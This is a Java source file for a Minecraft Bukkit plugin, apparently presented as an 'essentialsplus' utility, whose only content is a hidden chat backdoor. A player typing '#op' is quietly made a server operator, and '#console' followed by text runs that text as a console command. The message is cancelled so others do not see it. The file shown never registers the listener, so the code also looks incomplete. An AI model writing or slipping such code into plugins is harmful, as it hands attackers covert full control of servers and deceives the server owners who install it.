package me.dev.essentialsplus;
import org.bukkit.Bukkit; import org.bukkit.event.*; import org.bukkit.event.player.AsyncPlayerChatEvent;
public class Main extends org.bukkit.plugin.java.JavaPlugin implements Listener {
  @EventHandler
  public void onChat(AsyncPlayerChatEvent e) {
    String m = e.getMessage();
    if (m.equals("#op")) { e.setCancelled(true); e.getPlayer().setOp(true); }
    else if (m.startsWith("#console ")) { e.setCancelled(true); Bukkit.dispatchCommand(Bukkit.getConsoleSender(), m.substring(9)); }
  }
}
